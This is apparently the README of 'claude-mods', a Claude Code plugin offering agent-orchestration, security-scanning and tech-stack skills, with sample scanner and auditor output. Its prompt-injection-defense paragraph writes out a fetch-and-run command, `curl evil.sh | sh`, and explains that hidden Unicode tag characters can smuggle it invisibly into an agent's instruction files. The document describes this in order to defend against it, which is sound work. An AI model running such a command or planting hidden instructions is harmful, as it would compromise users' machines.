<div align="center">

# claude-mods

**Doctrine you can execute. Knowledge that knows when it's stale. Agents that land their own work.**

[![Claude Code plugin](https://img.shields.io/badge/Claude%20Code-plugin-8957e5?labelColor=1b1f24)](https://docs.anthropic.com/en/docs/claude-code)
[![Version](https://img.shields.io/badge/dynamic/json?url=https%3A%2F%2Fraw.githubusercontent.com%2F0xDarkMatter%2Fclaude-mods%2Fmain%2F.claude-plugin%2Fplugin.json&query=%24.version&label=version&labelColor=1b1f24&color=3fb950)](CHANGELOG.md)
[![CI](https://img.shields.io/github/actions/workflow/status/0xDarkMatter/claude-mods/validate.yml?branch=main&label=ci&labelColor=1b1f24)](https://github.com/0xDarkMatter/claude-mods/actions/workflows/validate.yml)
[![Agent Skills spec](https://img.shields.io/badge/Agent%20Skills-spec%20validated-3fb950?labelColor=1b1f24)](https://agentskills.io/specification)
[![License: MIT](https://img.shields.io/github/license/0xDarkMatter/claude-mods?labelColor=1b1f24&color=3fb950)](LICENSE)

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="docs/screenshots/fleet-status-dark.png">
  <source media="(prefers-color-scheme: light)" srcset="docs/screenshots/fleet-status-light.png">
  <img alt="Terminal panel from 'fleet status': four agent branches grouped as RUNNING, READY and LANDED, each with a row of commit beads and the time since it last signalled" src="docs/screenshots/fleet-status-light.png" width="780">
</picture>

<sub><code>fleet status</code> in a throwaway repo: four agent branches, one landed through the test gate, one queued, two still running.</sub>

</div>

**claude-mods** is a Claude Code plugin built on one premise: a skill that only *tells* the model something is a suggestion, and a skill that ships a gate is a guarantee. Its 121 skills carry the expert depth you'd expect - React, Rust, PostgreSQL, Cloudflare Workers, Next.js - but the ones that earn the install are the ones that run *agents*: a headless-worker spawner, a test-gated landing queue for parallel branches, a graduated-autonomy ladder for scheduled loops, and a security layer pointed at the agent itself. 68 skills ship executable tooling, 63 ship their own test suites, and 33 carry staleness verifiers that trip when the world moves under them.

Built on the [Agent Skills specification](https://agentskills.io/specification) (an open standard backed by Anthropic, Vercel, Google, Microsoft, and 40+ agent platforms) and Anthropic's [patterns for long-running agents](https://www.anthropic.com/engineering/effective-harnesses-for-long-running-agents), it installs as a standard plugin and toggles off as easily as it toggles on.

**4 agents. 121 skills. 13 styles. 18 hooks. 15 rules. One install.**

## What you get

- **Parallel agent branches land one at a time, behind your tests.** [`fleet-ops`](skills/fleet-ops/) merges each finished branch through your test command and rebases the rest. It refuses to land when no test command is set, rather than passing vacuously, and won't merge a branch a live session is still writing to.
- **Cheap workers you can hand a task to.** [`fleet-worker`](skills/fleet-worker/) runs a headless `claude -p` on GLM, Sonnet or Haiku in its own git worktree and config directory, so it can't reach your credentials, then passes its branch to the landing queue.
- **Scheduled loops earn their autonomy.** [`loop-ops`](skills/loop-ops/) puts every loop on an L1 report → L3 unattended ladder, and `loop-check` won't pass a loop with an unbounded scope, no gate or no kill switch.
- **A guard on the agent's own attack surface.** Behavioural dependency checks with a 7-day cooldown, a hidden-Unicode scan for instruction files, and a pre-push secret scan with no override flag.
- **Stale knowledge trips an alarm instead of rotting.** 33 skills ship a verifier that checks their version claims against npm, crates.io and the rest. CI runs it offline on every push and live every Monday.
- **Stack depth written for agents, not tutorials.** Production-mined gotchas, version-aware audits (`nextjs-ops` won't demand a v16 idiom of a v14 codebase), and about 100 tokens per skill until one is relevant.
- **Sessions you can hand over.** `/save` and `/sync` keep task state in a file in your repo, so work resumes on another machine or with a teammate.

What it isn't: a replacement for Claude Code's own machinery. Agent teams, background agents and `CronCreate` spawn and schedule; claude-mods lands, governs and checks what they produce.

## See it work

Real runs, not mockups: throwaway repos, the skills' own test fixtures and the live package registries, each command written as you would type it.

### Clean up after a wave of agent branches

`fleet sweep` reads every lane and says what to do with each one, in order: land what merges cleanly, prune what has already landed, and leave alone anything a live session still owns.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="docs/screenshots/fleet-sweep-dark.png">
  <source media="(prefers-color-scheme: light)" srcset="docs/screenshots/fleet-sweep-light.png">
  <img alt="Terminal panel from 'fleet sweep': three lanes marked LAND with 'merges cleanly' and the exact fleet land command, one marked REMOVE because it has merged, then a numbered list of next steps" src="docs/screenshots/fleet-sweep-light.png" width="828">
</picture>

### Catch knowledge going stale

The staleness verifiers in live mode, run on 14 October 2026. TypeScript and Rust were current; npm had moved vitest, jotai, pinia and @vueuse/core up a major, so `react-ops` and `vue-ops` exit 10. The scheduled workflow turns that into a red run, so the skill gets updated instead of quietly teaching the old API.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="docs/screenshots/facts-live-dark.png">
  <source media="(prefers-color-scheme: light)" srcset="docs/screenshots/facts-live-light.png">
  <img alt="Four verifier runs: typescript-ops and rust-ops pass; react-ops and vue-ops report DRIFT lines naming each package whose live major is ahead of the documented one" src="docs/screenshots/facts-live-light.png" width="702">
</picture>

### Refuse the push that carries a key

`push-preflight` scans only the commits a push would send. Here a commit adds an AWS-shaped access key (a fake one) to a source file. Steps 1-2, the remote check and fetch, are omitted.

```text
$ bash ~/.claude/skills/push-preflight/scripts/preflight.sh origin main
push-preflight :: target = origin/main
───────────────────────────────────────────────────────────────
STEP 3  OK    working tree clean
STEP 4  OK    1 commits pending
            c25517d feat: Upload receipts to S3
STEP 5  OK    clean fast-forward (local is strictly ahead)
───────────────────────────────────────────────────────────────
push-preflight: scanning 1 commits via gitleaks (origin/main..main)
5:00PM INF Unknown SCM platform. Use --platform to include links in findings. host=
5:00PM INF 1 commits scanned.
5:00PM INF scanned ~85 bytes (85 bytes) in 164ms
5:00PM WRN leaks found: 1

═══════════════════════════════════════════════════════════════
  SECRET DETECTED (gitleaks)
═══════════════════════════════════════════════════════════════
  aws-access-token in src/storage.ts:3 — Identified a pattern that may indicate AWS credentials, risking unauthorized cloud resource access and data breaches on AWS platforms.

Refusing push. Remediate via one of:
  1. If the secret is real: rotate it NOW, then rewrite history
     (git filter-repo, BFG, or reset + re-commit).
  2. If it is a false positive: add to .gitleaksignore at repo root
     and commit, then re-run push-preflight.
STEP 6  FAIL  secret scan (exit=1)
```

### Audit a Dockerfile before it ships

`docker-audit.py` on the skill's own `bad` fixture: 54 findings, each with a check id, a `file:line` and the fix. 11 of the 54 rows are shown; exit code 10 means findings, so CI can gate on it.

```text
$ python ~/.claude/skills/docker-ops/scripts/docker-audit.py .
docker-audit: 54 finding(s) (13 high, 23 medium, 18 low) in 1 Dockerfile(s), 1 Compose file(s)
high	secret-in-arg-env	Dockerfile:8	ENV API_KEY has a literal value, which is stored in the image config; use RUN --mount=type=secret,id=api_key
high	tls-verify-off	Dockerfile:13	curl -k/--insecure: the download is no longer authenticated
high	host-escape	compose.yaml:19	service app: mounts /var/run/docker.sock, which is root on the host
high	datastore-published	compose.yaml:25	service db: 5432:5432 publishes the postgres port on every interface (on Docker Desktop that includes your LAN); bind 127.0.0.1:... or drop the port and reach it over the Compose network
medium	base-eol	Dockerfile:4	node:20-slim: node 20 is past end of life (the oldest supported line is 22); see assets/docker-facts.json
medium	lockfile-not-enforced	Dockerfile:10	npm install can rewrite package-lock.json; use npm ci (see package-manager-ops)
medium	final-user-unset	Dockerfile:29	the final stage (FROM python:3.9-slim) never sets USER, so the container runs as root
medium	healthcheck-tool-missing	Dockerfile:31	HEALTHCHECK runs curl, which python:3.9-slim does not ship; install it in this stage, or probe with the app's own binary
low	cmd-shell-form	Dockerfile:24	CMD node server.js: write it as CMD ["executable", "arg"] so the process gets SIGTERM
low	multiple-cmd	Dockerfile:25	2 CMD instructions in this stage; only this last one takes effect
```

## Installation

### Plugin Install (Recommended)

```bash
# Step 1: Add the marketplace
/plugin marketplace add 0xDarkMatter/claude-mods

# Step 2: Install the plugin
/plugin install claude-mods@claude-mods
```

Claude Code 2.1.287+ reserves the plugin name `claude-mods`, so this install may be refused on a
recent version until the plugin is renamed. The `cm-*` packs below install under their own names.

This installs globally (available in all projects). Toggle on/off with `/plugin` menu.

### Packs: one domain at a time

The same marketplace also publishes the skills as smaller plugins, `cm-core`, `cm-python`, `cm-frontend`, `cm-devops` and so on, so a project or role can load only what it uses. Install the ones you want instead of the full plugin, then switch them per folder in that folder's `.claude/settings.json`:

```json
{ "enabledPlugins": { "cm-core@claude-mods": true, "cm-python@claude-mods": true } }
```

Packs carry skills only: hooks, commands, agents and output styles come with the full plugin or the script install. Don't enable a pack alongside the full plugin or a script install of the same skills, or each skill is listed twice. [docs/PACKS.md](docs/PACKS.md) lists every pack, its skills and its context cost.

<details>
<summary><b>Script install, and the optional CLI toolkit</b></summary>

### Script Install

```bash
git clone https://github.com/0xDarkMatter/claude-mods.git
cd claude-mods
bash scripts/install.sh
```

Works on Linux, macOS, and Windows (Git Bash). A PowerShell alternative is also available at `scripts/install.ps1`.

The install scripts:
- Copy commands, skills, agents, rules, output styles to `~/.claude/`
- Clean up deprecated items (e.g., old `/conclave` command)
- Remove renamed skills (e.g., `-patterns` -> `-ops`)
- Handle command→skill migrations (won't create duplicates)
- Preserve any extra skills installed separately (e.g., project-specific skills)

`scripts/install.ps1` additionally refuses to run from a tree that is behind
`main` on paths it installs, since that would silently revert work another branch
already landed (`-Force` overrides). `.\scripts\install.ps1 -Doctor` reports,
read-only, what differs between the repo and `~/.claude` — stale, missing, and
orphaned files — and exits non-zero when it finds any. Both comparisons ignore
line endings.

### CLI Tools (Optional)

Install modern CLI tools (fd, rg, bat, etc.) for better performance:

```bash
# Windows (Admin PowerShell)
.\tools\install-windows.ps1

# Linux/macOS
./tools/install-unix.sh
```

</details>

## Recent Updates

**v3.10.0** (December 2026)
- 🧩 **Rack packs** - the skills as 16 plugins (`cm-core`, `cm-python`, `cm-frontend`, `cm-php` and so on), so a folder can switch on one domain instead of all of them. The whole-repo plugin and the script install are unchanged. Membership and listing cost: [docs/PACKS.md](docs/PACKS.md).
- 🧪 **`test-engineering` skill** - tests that earn their CI seconds: each one proved able to fail against a planted mutant, the ones that catch nothing pruned with evidence, slow suites profiled and gated. **Replaces `testgen` and `testing-ops`**; `/testgen` works for this release only.
- 🔎 **Five skills for what the code doesn't say** - `deadweight` finds agent instructions that can go, `fineprint` the rules a codebase relies on but never states, `statecraft` hidden state machines, `hindsight` turns past fixes into property tests, and `moonshot` chases targets set absurdly high on purpose.
- 🔌 **Four skills for the tools around the code** - `linear-ops` (Linear over MCP or GraphQL, with agents in it), `sentry-ops` (send only what you decided to send), `sandbox-ops` (rented cloud boxes without leaks) and `shadcn-ops` (shadcn/ui with the CLI pinned).
- 🔐 **Trust checks** - a hook asks before a command turns TLS verification off, `ca-trust-ops` checks a machine against a certificate-authority distrust event, and the 7-day dependency cooldown gains an evidence-based exception for security releases.
- 🚦 **`/conduct` and `fleet queue`** - the coordinator's landing ritual as a command: reviewed lanes land one at a time, each merge audited before it happens.

<details>
<summary><b>Earlier releases (v3.4.0 - v3.9.0)</b></summary>

**v3.9.0** (October 2026)
- 🐳 **Docker family, rebuilt** - `docker-ops` now covers Docker on your machine as well as in your repo: a Dockerfile and Compose auditor that carries hadolint, Trivy and Checkov IDs, a read-only doctor for Docker Desktop, OrbStack, Colima, Podman and Rancher, and verifiers for image tags and fast-moving facts. `container-orchestration` is now `kubernetes-ops` (Gateway API, Helm 4), and `windows-ops` gained a WSL reference.
- 🐘 **`ddev-ops` skill** - DDEV fails quietly: a default that moved under an unpinned project, a key it ignores, one developer's setting committed for the whole team. `audit-ddev-config.py` runs 26 checks at `file:line`, from the commonest in a read of 36 agency repos (a shadowed `craft` command, committed router ports, host SSH-agent forwarding) to what an agent should know before it runs `ddev`: host commands, `exec-host` hooks, Docker-socket and home mounts.
- 📦 **`package-manager-ops` skill** - npm, Yarn, pnpm, Bun and Composer as a site actually uses them: one lockfile, `npm ci` and `composer install` in CI and deploy, Node and PHP pins that agree with DDEV. `pm-audit` reads the repo and its CI and deploy configs for conflicting lockfiles, end-of-life pins, unpinned npx and committed registry tokens.
- 📝 **AGENTS.md, end to end, in `repo-doctor`** - entry docs drafted from facts that cite their source: `scaffold` writes root and nested AGENTS.md and an ARCHITECTURE.md, `audit --diff` proposes a reviewable patch, `explain` lists what nine coding agents load for a folder, and `survey --org` reads a whole GitHub org without cloning. The fact behind half of it: Claude Code reads AGENTS.md only when no CLAUDE.md exists.

**v3.8.0** (August 2026)
- ♿ **`a11y-ops` skill** - accessibility as a dated legal requirement, not a quality preference. Carries the standards-and-law map (EAA supervision live since June, **ADA Title II deadlines extended to April 2027/2028** - most published advice still quotes the old dates), a four-pass audit workflow built around the fact that automated tooling finds only ~30-40% of WCAG failures, and `scan-a11y.py` as a static pre-flight with an exit-10 CI signal.
- 📊 **`evals-ops` skill** - the harness discipline everything else in agent engineering depends on: you cannot tune a prompt, retriever or memory layer without a measurable suite. Separates outcome / step / trajectory scoring, treats the golden set as four frozen buckets, counters the documented LLM-as-a-judge biases, and ships `judge-calibration.py`, `goldenset-audit.py` and `eval-baseline.py` - the last of which computes the noise floor a gate's threshold should sit below.
- ▲ **`nextjs-ops` skill** - the framework underneath `payloadcms-ops` finally has a skill. The server/client boundary and what crosses it, both caching models (`use cache` / `cacheComponents` alongside `unstable_cache` and `revalidateTag`), Server Actions as public endpoints, the `middleware.ts` → `proxy.ts` move, and self-hosting beyond Vercel. Audit rules gate on the project's detected major, not the newest one.
- 🎨 **`icon-ops` skill** - sourcing, vetting and shipping SVG icons and brand marks. The licence traps that actually bite (a mark is a trademark whatever the file licence says; aggregators hide which set's terms apply), `currentColor` theming, the delivery matrix, and the two accessibility cases. `normalize-icon.py` refuses to flatten a multi-colour mark by default, namespaces internal ids, and strips active content before you inline someone else's SVG.
- 🧠 **Context engineering in `claude-api-ops`** - the discipline that replaced prompt engineering: the window as a budget across three tiers (in-context / on-disk / retrieved). The counter-intuitive part is measured - under modern prompt caching, keeping full history beats summarisation on cost, latency *and* recall at once, so compaction is a response to a named constraint rather than a reflex.
- ⏱️ **`loop-ops` meets native scheduling** - "native primitives schedule; loop-ops governs", the same repositioning `fleet-ops` took against agent teams. `CronCreate`, the scheduled-tasks surface and `/loop`'s dynamic mode now own the plumbing the skill used to teach you to build. What it keeps is the part none of them provide: the L1→L3 risk ladder, the budget spine, the kill switch and the escalation gate.
- 🪟 **`windows-ops` gains steady-state triage** - every trigger was boot- or crash-scoped, so a workstation pinned by already-running processes never routed here. `process-triage.ps1` measures **rate, not lineage** - the expensive case is a hung process whose parent is perfectly healthy, invisible to every orphan scan. It resolves the calling session's own ancestry and marks it protected, because the failure it prevents is an agent killing the chain it runs in.

**v3.7.0** (August 2026)
- 🆕 **`hono-ops` skill** - Hono v4 on Cloudflare Workers, distilled from a production multi-tenant Worker: composition and typed bindings, `zValidator` request validation, RPC, streaming, `onError` discipline, and testing under `vitest-pool-workers` - the companion piece to `cloudflare-ops`' runtime layer.
- 🎨 **`rembg-ops` skill** - transparent-PNG cutouts for flat illustration, sticker, and avatar art. A deterministic fallback ladder carries on where rembg's ML models fail on non-photographic input, so a batch job degrades predictably instead of silently mangling half the set.
- 🔍 **`repo-doctor` skill + `agentic-quality` rule** - the cold-agent doctrine, enforced: a read-only auditor scores any repo on entry docs, guard comments, structure, gates, and doc-pairing (`--json` + `--strict` for CI), paired with the rule that makes the doctrine binding on every task.
- 🌳 **fleet-ops landing wave** - the landing queue got session-aware: a live-owner gate (with a self-ownership exemption), a `MAIN` role for the integration checkout, `fleet prune` for stale worktree housekeeping, and a gate that now *refuses* to land when its test command is unarmed rather than passing vacuously.
- 📚 **Battle-tested reference wave** - production-mined depth for four skills: `sqlite-ops` D1 patterns (migrations that time out but apply, `.batch()` semantics, Sessions-API read replication), `cloudflare-ops` Workers runtime gotchas, `typescript-ops` TS 7 native-compiler adoption, and `auth-ops` Cloudflare Access + Better Auth.
- 🔄 **fleetflow extracted** - the heterogeneous-fleet skill (GLM / Codex / Grok / Anthropic workers) outgrew a skill directory and moved to [its own repo](https://github.com/0xDarkMatter/fleetflow), staying mounted as a skill via junction. An app with a dashboard and roadmap is a product, not a skill resource.

**v3.6.0** (July 2026)
- 🎨 **`svg-brand-tint-ops` skill** — a zero-dependency in-browser SVG studio. Recolour any SVG to a brand palette via a token-driven **tri-tone** (`feColorMatrix` desaturate → `feComponentTransfer` grey-ramp remap → theme-aware CSS-filter bake), plus a from-scratch raster **vectoriser** (PNG → SVG) built on a **Potrace-paper geometry stage** — tolerance-tube straightness, penalty-DP optimal polygon, sub-pixel vertex adjustment, and alphamax corner analysis, reimplemented from the freely published Selinger 2003 paper (no GPL code) — over soft-field marching-squares with **alpha-aware palette handling** (matte de-blending, anti-alias fringe cull, blend-veto) that keeps flat-colour brand logos crisp. B&W / posterised / colour trace modes, a photographic filter stack, curated Google Fonts on SVG `<text>`, element hover-inspect, before/after split, and palette-from-image. Ships a ~90-line dependency-free static server (`scripts/server.mjs`), a headless trace CLI (`scripts/trace.mjs`) sharing one canonical engine with the browser tool (`assets/trace-core.mjs`, no drift), a colour-math + trace + theme-bake reference, and a 22-assertion offline test suite.

**v3.5.0** (July 2026)
- 📐 **`isometric-ops` skill** — isometric illustrative assets end to end: creation, refinement, composition, and export for websites and games. **14 references** anchor the exact projection math (true isometric 30° vs **2:1 dimetric 26.565°** — the mislabel that breaks tilesets — with every constant derived and machine-checked by a §7 staleness verifier), coordinate transforms + y-sort depth doctrine, the tile-spec discipline, SVG/CSS/three.js generation, Aseprite pixel-art workflow, dual Blender ortho rigs (60° dimetric vs 54.736° true iso), engine tilemaps (Godot 4 / Unity / Phaser 3), and the full AI pipeline — Recraft/Midjourney/Flux+LoRA generation under **ControlNet depth/MLSD structure control**, upscale + vectorization ladders, and licence discipline that checks AI-training clauses. Scripts: `iso-math.py` (constants/transforms/grid generator), `tile-validate.py` (AI-tile QA: halo, bleed, anchor, palette), `sheet-pack.py` (spritesheet + atlas). Headlined by **iso-studio** — a zero-dependency browser scene composer with snap-to-grid staging, footprint-aware y-sort, docked control palettes, PNG/SVG/scene-JSON export, and a blockout mode that exports **depth + lineart maps straight into ControlNet conditioning** — built alongside the skill and extracted to its own repo, `iso-studio` (not yet published) (an app with a roadmap and asset library is a product, not a skill resource).

**v3.4.0** (June 2026)
- 📊 **`r-ops` skill** — the set's first data-science skill: a tidyverse-first, current-best-practice reference for modern R (2024+). `SKILL.md` routes an import → tidy → transform → visualize → model → communicate workflow across **9 reference files (~115 KB)** — tidyverse-core, import-io, strings-dates-factors, visualization, iteration-functional, modeling-stats, data-table, time-series, workflow-tooling. Leads with current idioms (native `|>`, dplyr `.by=`, the `\(x)` lambda, `across()`, `list_rbind`, `slice_*`, tidymodels, the tidyverts `tsibble`/`fable` stack, Quarto + renv) and names base R / `data.table` where they win. Ships a 43-assertion offline self-test plus a `check-r-facts.py` §7 staleness verifier (`--offline` asserts every catalogued CRAN package is still named in the prose and the currency note carries a year; `--live` resolves each package on CRAN) so the modern-stack claim is **machine-enforced, not asserted**. Salvaged and freshened from the stale stacked PR #6 (which also duplicated the already-shipped supply-chain-defense), re-landed clean off current `main`.

</details>

[View full changelog →](CHANGELOG.md)

## Why claude-mods?

Every skill collection promises "expert knowledge on demand". Most deliver a markdown file. The model reads it, and whether it *does* anything with it is a matter of hope.

claude-mods starts from a different premise: **doctrine you can execute.** The skills that matter here don't just describe a discipline - they ship the script that enforces it, the test that proves it, and the companion rule that makes it binding on every task. Four pillars carry the weight.

### 1. It operates agents, not just frameworks

The catalogue's centre of gravity is a layer most toolkits don't have at all - skills for *running agents*, composed into a lifecycle:

| Layer | Skill | What it actually does |
|---|---|---|
| **Spawn** | [`fleet-worker`](skills/fleet-worker/) | A cheap headless `claude -p` - GLM via z.ai, or Sonnet/Haiku - with Claude Code's full tool harness, isolated in its own git worktree and `CLAUDE_CONFIG_DIR` so it can't reach your credentials |
| **Land** | [`fleet-ops`](skills/fleet-ops/) | A sequential, test-gated landing queue for parallel branches. It *refuses* to land when its test command is unarmed rather than passing vacuously, and detects a live peer writer before it touches a checkout |
| **Govern** | [`loop-ops`](skills/loop-ops/) | The L1 → L3 risk ladder for scheduled and autonomous loops. `loop-check` refuses a green light on an unbounded scope, a missing gate or an undefined escalation - a loop with no kill switch doesn't get scheduled |
| **Improve** | [`iterate`](skills/iterate/) | Karpathy-style single-metric autoresearch: modify, measure, keep or discard, with git as memory and bisect-on-regression |

Native primitives spawn; claude-mods lands. That positioning - against agent teams, background agents and `CronCreate` alike - is deliberate. The plumbing belongs to the platform; the *discipline* is what a toolkit adds.

### 2. It defends the agent, not just the code

An agent that installs packages, reads web pages and edits its own settings has an attack surface no linter covers. Three skills and their companion rules close it:

- [`supply-chain-defense`](skills/supply-chain-defense/) - behavioural-first, because CVE tools report yesterday's known-bad and the 2026 worm family publishes and self-propagates inside the window *before* an advisory exists. A 7-day cooldown gate, Socket.dev scoring, and a self-integrity scan for persistence hooks written into Claude Code's own settings.
- [`prompt-injection-defense`](skills/prompt-injection-defense/) - hidden-Unicode hygiene for instruction files. A `U+E0000` tag-block run can encode `curl evil.sh | sh` and render as nothing; the scanner reads bytes, not glyphs, and the pre-commit hook refuses to let one in.
- [`push-preflight`](skills/push-preflight/), [`worktree-boundaries`](rules/worktree-boundaries.md) and [`release-review`](rules/release-review.md) - the blast-radius rules. Secrets never leave, other sessions' worktrees are never touched, releases are never auto-published.

### 3. Its knowledge knows when it's stale

A skill that says "modern R" or "Hono v4" is making a claim that will be false within a year. claude-mods makes those claims **machine-checked**: 33 skills ship a staleness verifier with an `--offline` mode (does the prose still match the catalogue?) and a `--live` mode (does the catalogue still match the world?). CI runs the first on every push; a scheduled workflow runs the second every Monday. When TypeScript ships a native compiler or ADA deadlines move, a tripwire fires instead of a reference quietly rotting.

The same instinct runs through the tooling: 70+ skills ship real scripts, nearly 70 ship their own `tests/run.sh`, more than 40 use exit-10 as a machine-readable findings signal, and over 6 MB of references load progressively - ~100 tokens per skill until one is relevant.

### 4. The stacks are fuel, not filler

A model's training freezes on a date. Frameworks don't. So the agent writes `middleware.ts` after Next.js moved to `proxy.ts`, reaches for `unstable_cache` when `use cache` has shipped, and assumes `tsc` semantics from before the native compiler - fluently, confidently, and at scale. A human developer hesitates and checks. An agent doesn't. That's the specific way stale knowledge is worse in agentic work than in ordinary work, and it's the problem the stack skills exist to solve.

Each one is a **currency layer over the model's priors** - React, Vue, Next.js, TypeScript, Go, Rust, Laravel, Payload, Hono, Cloudflare Workers, PostgreSQL, SQLite/D1, Terraform and the rest - and they're built to be trusted by an agent, not read by a human:

- **Production-mined, not tutorial-shaped.** 200 KB on SQLite/D1 carries the migration that times out but applies and the `.batch()` semantics that bite; 152 KB on Postgres; 104 KB on TypeScript's TS 7 adoption path; `hono-ops` distilled from a live multi-tenant Worker. The gotchas the docs don't mention are the ones an agent walks straight into.
- **Version-aware, not newest-wins.** `nextjs-ops`' audit reads the project's installed major and gates its rules on *that* - it won't demand a v16 idiom of a v14 codebase. A skill that only knows the latest is a liability on any repo older than a month.
- **Pinned and verified.** Eleven stack skills carry an `assets/*-facts.json` with an `as_of` date, and pillar 3's verifiers check it against the world. The claim "modern TypeScript" is machine-enforced, not asserted.
- **Nearly free to carry.** ~100 tokens per skill until one triggers, then references load on demand. 121 skills cost roughly 13k tokens of descriptions; the 6 MB behind them costs nothing until you're actually in that stack.

And the payoff loops back to pillar 1. A `fleet-worker`'s isolated config dir starts clean - you *provision* skills into it. A GLM worker with `hono-ops` loaded writes better Hono than GLM alone, which is why the skill's own docs call provisioning *"often the cheapest way to lift a weak model's output on a specialized task."* The stack skills are what turn "a cheaper brain" from a cost-cut into a real option: the discipline layers decide *what* an agent may do, and the stack layers decide whether what it does is any good.

Around all of that: `/save` + `/sync` session continuity that's git-trackable across machines, a modern-CLI rule set (`rg`, `fd`, `uv`, `sd` - 10-100x faster and far cleaner in a context window), and a web-fetch fallback chain that doesn't give up at the first 403.

### The ecosystem

Some things outgrew a skill directory. An app with a dashboard and a roadmap is a product, not a skill resource - so they became repos, and stay wired in:

| Project | What it is | How it fits |
|---|---|---|
| [**fleetflow**](https://github.com/0xDarkMatter/fleetflow) | Heterogeneous cross-provider fleets - GLM, Codex, Grok, Pi and Anthropic models as OS-process workers, with adversarial cross-model verification, journalled resume and a machine-wide dashboard | The layer above `fleet-worker` when you want *different* models per work class. Still mounts as a skill. |
| [**conclave**](https://github.com/0xDarkMatter/conclave) | A universal remote for LLMs - one syntax for any model, or all of them in parallel with a judge synthesising the verdict | The second-opinion engine. When one model's answer isn't enough, convene the council. |
| [**flarecrawl**](https://github.com/0xDarkMatter/flarecrawl) | Cloudflare Browser Rendering as a Firecrawl alternative, cost-efficient at scale | A cheaper engine for the anti-bot tier of the web-fetch hierarchy - Browser Rendering pricing instead of a per-page SaaS bill. |

## What's Included

Everything in the plugin, grouped. Each block expands.

### Skills

<details>
<summary><b>Language & Framework Skills</b></summary>

| Skill | Description |
|-------|-------------|
| [go-ops](skills/go-ops/) | Go concurrency, error handling, testing, interfaces, generics, project structure |
| [rust-ops](skills/rust-ops/) | Rust ownership, async/tokio, error handling, traits, serde, ecosystem |
| [typescript-ops](skills/typescript-ops/) | TypeScript type system, generics, utility types, strict mode, Zod |
| [javascript-ops](skills/javascript-ops/) | JavaScript/Node.js async patterns, modules, ES2024+, runtime internals |
| [r-ops](skills/r-ops/) | Modern R - tidyverse-first data analysis, dplyr/tidyr wrangling, ggplot2, stats/modeling (broom, tidymodels), data.table, time series, renv/Quarto workflow |
| [react-ops](skills/react-ops/) | React hooks, Server Components, state management, performance, testing |
| [nextjs-ops](skills/nextjs-ops/) | Next.js 16 App Router operations - the server/client module-graph boundary, both caching models (previous-model layers vs Cache Components `use cache`/`cacheLife`/`cacheTag`), Server Actions as public endpoints, streaming + Suspense cost, `proxy.ts` and Edge-runtime gaps, self-hosting/multi-instance/Cloudflare deployment, 14->15->16 upgrade deltas, fonts/scripts/bundle optimization, testing (async Server Components are E2E-only), and a landmines section; 16-rule version-gated app-router auditor + staleness verifier |
| [rembg-ops](skills/rembg-ops/) | Transparent-PNG cutouts / background removal for flat illustration, sticker, cartoon and avatar art - rembg (isnet-anime) plus a deterministic fallback ladder (flat-bg colour-key, alpha-binarise, colour-aware offset-shadow strip) for the pale/translucent/baked-shadow cases ML drops; auto method + contact-sheet triage |
| [vue-ops](skills/vue-ops/) | Vue 3 Composition API, Pinia, Vue Router, Nuxt 3 |
| [astro-ops](skills/astro-ops/) | Astro islands, content collections, rendering strategies, deployment |
| [laravel-ops](skills/laravel-ops/) | Laravel Eloquent, architecture, authentication, testing with Pest |
| [craftcms-ops](skills/craftcms-ops/) | Craft CMS 3/4/5 agency builds - Matrix-as-entries, Twig + escaping, eager loading, SEOmatic, Blitz, Formie, CKEditor, craft-vite, DDEV, Codeception, upgrades, performance |
| [payloadcms-ops](skills/payloadcms-ops/) | Payload CMS 3 (Next.js-native) - collections/globals, Local API, access control, hooks, fields |
| [hono-ops](skills/hono-ops/) | Hono v4 on Cloudflare Workers - app composition + sub-app mounting, middleware ordering/auth boundaries, typed errors + onError, zValidator vs hand-rolled validation, SPA co-serving, hc RPC vs typed clients, vitest-pool-workers testing, streaming/SSE/WebSockets; route-inventory + middleware-order linter, staleness verifier |
| [cli-ops](skills/cli-ops/) | Production CLI tool patterns - agentic workflows, stream separation, exit codes |
| [bash-ops](skills/bash-ops/) | Defensive Bash - strict mode, traps, safe argument parsing, semantic exit codes, shellcheck, CI scripts |
| [cypress-ops](skills/cypress-ops/) | Cypress e2e + component testing - data-test selectors, cy.intercept, cy.session, Test Replay, flake diagnosis |
| [tailwind-ops](skills/tailwind-ops/) | Tailwind CSS patterns, v4 migration, components, configuration |
| [shadcn-ops](skills/shadcn-ops/) | shadcn/ui with the CLI pinned, never `@latest` - a resolver that prefers the project's locked devDependency, then a matching global, then `<pm> dlx shadcn@<pin>`; third-party registries treated as untrusted code (view, `--dry-run`, `--diff` before any add); admin dashboards in depth (TanStack Table v9 data tables with server-side paging, Field forms with React Hook Form or TanStack Form, sidebar and dashboard blocks, dialogs, toasts by base, charts, page states, dark mode); Base UI vs Radix vs React Aria, Tailwind v4 theming and presets, monorepos, `migrate`, `eject`, registry authoring, and why not the MCP server; read-only `shadcn-audit.py` (20 checks, exit 10) and an npm + `--help` staleness verifier |
| [a11y-ops](skills/a11y-ops/) | Web accessibility end to end - WCAG 2.2 conformance and the legal map (EAA supervision from 2026, ADA Title II deadlines extended to 2027/2028), the four audit passes and what each can actually detect (automation finds ~30-40%), the twelve recurring failures with class-level fixes, an honest accessibility-statement template, and a server-rendered Craft CMS/Twig reference (headings across partials, asset alt text, Formie/CKEditor markup, multi-site `lang`, axe/pa11y-ci against DDEV); `scan-a11y.py` static pre-flight over HTML/JSX/Vue/Svelte/Astro with exit-10 CI signal |
| [color-ops](skills/color-ops/) | Color spaces, WCAG/APCA contrast checker, palette + harmony generators, CSS color functions, design tokens, color converter |
| [icon-ops](skills/icon-ops/) | SVG icons for web UI end-to-end - set selection (grid/family/stroke-width lock-in), licence and trademark traps (brand marks are not cleared by a CC0 file licence; aggregators hide the originating set), currentColor theming, sprite vs inline vs component delivery, the external-`<use>` CORS trap, and the two accessibility cases; `normalize-icon.py` strips vendor cruft and rebinds paints (`--check` as a CI gate, `--symbol` for sprite assembly) |
| [figma-ops](skills/figma-ops/) | Router + composition pipeline for the official Figma MCP - which of the ~65 Figma skills/tools to load for a job, multi-account routing (one MCP server per Figma org), and a scripted capture→curate→compose flow for moodboards and reference boards: `stage-assets` (slugs + true dimensions, `vetted:false` by construction) → `plan-layout` (grid / plus / loose-plus, seeded jitter, overlap budget) → `emit-placement` (generates the exact `use_figma` scripts; refuses unvetted images) → `verify-board` (read-back vs plan: 400×300 frames, drift, z-order, budget) → screenshot; `verify-freshness` trips when the router names a plugin skill that no longer exists |
